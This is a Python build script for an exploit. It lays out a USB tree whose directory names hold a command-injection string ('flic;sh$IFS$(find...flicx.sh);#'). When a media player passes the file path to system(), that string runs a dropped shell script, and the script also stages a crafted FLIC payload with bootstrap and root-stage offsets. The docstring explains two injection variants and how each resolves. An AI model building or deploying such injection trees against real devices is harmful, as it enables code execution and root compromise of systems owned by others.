#!/usr/bin/env python3
"""Build the path-injection USB tree for the FLIC g_file_test / g_uri call sites.

The exploit does not need a specially crafted basename.  The shell command is
encoded in directory names plus the path separators that the kernel returns in
CTrackInfo::getURL().  A FLIC file lives below those directories; the path itself
is the command string passed to system() after the resolver rewrites the GOT.

Variants
--------
a (recommended, mount-name independent, uses literal /media from the shell):
    <usb>/flicx.sh
    <usb>/flic;sh$IFS$(find$IFS/media$IFS-name${IFS}flicx.sh);#/flicx.mp4
    URL: /media/<mount>/flic;sh$IFS$(find$IFS/media$IFS-name${IFS}flicx.sh);#/flicx.mp4
    -> /media/<mount>/flic: not found
    -> sh /media/<mount>/flicx.sh
    -> #/flicx.mp4 commented out

b (one folder, uses $PWD as slash source; requires cwd=/ in the media process):
    <usb>/flicx.sh
    <usb>/flic;sh${IFS}$(find${IFS}${PWD}media${IFS}-name${IFS}flicx.sh);#/flicx.mp4
    URL: /media/<mount>/flic;sh${IFS}$(find${IFS}${PWD}media${IFS}-name${IFS}flicx.sh);#/flicx.mp4

The installer must pass the boot and root offsets reported by the FLIC builder;
this script only lays out the already-built FLIC file and generates flicx.sh.
"""
from __future__ import annotations

import argparse
import json
import os
import re
import shutil
import sys
from pathlib import Path

HERE = Path(__file__).resolve().parent
TEMPLATE = HERE / "x.sh.template"
SAFE_NAME = re.compile(r"^[A-Za-z0-9][A-Za-z0-9._-]*$")
FORBIDDEN = set("/\\'\"`\n\r\t ")


def validate_name(value: str, what: str) -> str:
    if not SAFE_NAME.match(value) or any(c in FORBIDDEN for c in value):
        raise SystemExit(f"make_tree: invalid {what}: {value!r}")
    return value


def layout(variant: str, script_name: str, flic_name: str) -> tuple[list[str], str]:
    """Return (directory components, URL path template with @MOUNT@)."""
    if variant == "a":
        d1 = "flic;sh$IFS$(find$IFS"
        d2 = f"media$IFS-name${{IFS}}{script_name});#"
        return [d1, d2], "@MOUNT@/" + d1 + "/" + d2 + "/" + flic_name
    if variant == "b":
        d1 = f"flic;sh${{IFS}}$(find${{IFS}}${{PWD}}media${{IFS}}-name${{IFS}}{script_name});#"
        return [d1], "@MOUNT@/" + d1 + "/" + flic_name
    raise SystemExit(f"make_tree: unknown variant {variant!r}")


def shell_word_for_path(components: list[str], flic_name: str) -> str:
    """A shell word that resolves to $M/<dirs>/<file> without expanding names."""
    parts = ['"$M"'] + ["'" + c + "'" for c in components] + ["'" + flic_name + "'"]
    return "/".join(parts)


def main(argv: list[str] | None = None) -> int:
    p = argparse.ArgumentParser(description=__doc__,
                                formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("--flic", required=True, type=Path,
                   help="already-built FLIC payload (e.g. flicx.mp4 from the builder)")
    p.add_argument("--out", required=True, type=Path, help="output USB tree directory")
    p.add_argument("--boot-offset", required=True, type=int,
                   help="offset of bootstrap.sh inside the FLIC file")
    p.add_argument("--root-offset", required=True, type=int,
                   help="offset of root_stage.sh inside the FLIC file")
    p.add_argument("--variant", choices=("a", "b"), default="a")
    p.add_argument("--script-name", default="flicx.sh")
    p.add_argument("--flic-name", default="flicx.mp4")
    p.add_argument("--mount-name", default="MOUNT",
                   help="example mount directory name for the printed URL")
    p.add_argument("--force", action="store_true", help="replace an existing --out tree")
    p.add_argument("--manifest", type=Path, default=None,
                   help="optional JSON manifest path (default: <out>.layout.json next to the tree)")
    args = p.parse_args(argv)

    if not TEMPLATE.is_file():
        print(f"make_tree: template missing: {TEMPLATE}", file=sys.stderr)
        return 2
    if not args.flic.is_file():
        print(f"make_tree: FLIC file missing: {args.flic}", file=sys.stderr)
        return 2
    if args.boot_offset < 0 or args.root_offset <= args.boot_offset:
        print("make_tree: offsets invalid (need 0 <= boot < root)", file=sys.stderr)
        return 2
    script_name = validate_name(args.script_name, "script name")
    flic_name = validate_name(args.flic_name, "FLIC name")
    if not flic_name.lower().endswith(".mp4"):
        print("make_tree: warning: the media filter expects a supported extension "
              "such as .mp4", file=sys.stderr)
    size = args.flic.stat().st_size
    if size <= 4096:
        print(f"make_tree: warning: FLIC file is {size} bytes; the decoder does "
              "not reach a frame at <=4096 bytes", file=sys.stderr)
    if args.root_offset >= size:
        print(f"make_tree: root offset {args.root_offset} is outside the "
              f"{size}-byte FLIC file", file=sys.stderr)
        return 2

    components, path_template = layout(args.variant, script_name, flic_name)
    if args.out.exists():
        if any(args.out.iterdir()) and not args.force:
            print(f"make_tree: {args.out} exists and is not empty (use --force)",
                  file=sys.stderr)
            return 2
        if args.force:
            shutil.rmtree(args.out)

    tree = args.out
    (tree / Path(*components)).mkdir(parents=True, exist_ok=True)
    shutil.copyfile(args.flic, tree / Path(*components) / flic_name)
    os.chmod(tree / Path(*components) / flic_name, 0o644)

    tpl = TEMPLATE.read_text(encoding="utf-8")
    if "@FLIC_PATH_EXPR@" not in tpl or "@BOOT_OFFSET@" not in tpl:
        print("make_tree: template placeholders missing", file=sys.stderr)
        return 2
    xsh = tpl.replace("@FLIC_PATH_EXPR@", shell_word_for_path(components, flic_name))
    xsh = xsh.replace("@BOOT_OFFSET@", str(args.boot_offset))
    script = tree / script_name
    script.write_text(xsh, encoding="utf-8")
    os.chmod(script, 0o755)

    url = path_template.replace("@MOUNT@", "/media/" + args.mount_name)
    manifest = {
        "variant": args.variant,
        "script_name": script_name,
        "flic_name": flic_name,
        "directories": components,
        "url_example": url,
        "command": url,
        "boot_offset": args.boot_offset,
        "root_offset": args.root_offset,
        "flic_size": size,
        "script": script_name,
    }
    # Keep the USB tree itself free of helper files other than x.sh.  The
    # manifest belongs beside the tree so the installer can read the offsets
    # and the command without writing metadata onto the stick.
    manifest_path = args.manifest or (tree.parent / (tree.name + ".layout.json"))
    manifest_path.parent.mkdir(parents=True, exist_ok=True)
    manifest_path.write_text(json.dumps(manifest, indent=2) + "\n", encoding="utf-8")

    print(f"tree: {tree}")
    print(f"variant: {args.variant}")
    print(f"mount example: /media/{args.mount_name}")
    print(f"command URL: {url}")
    print(f"x.sh: {script}")
    print(f"manifest: {manifest_path}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
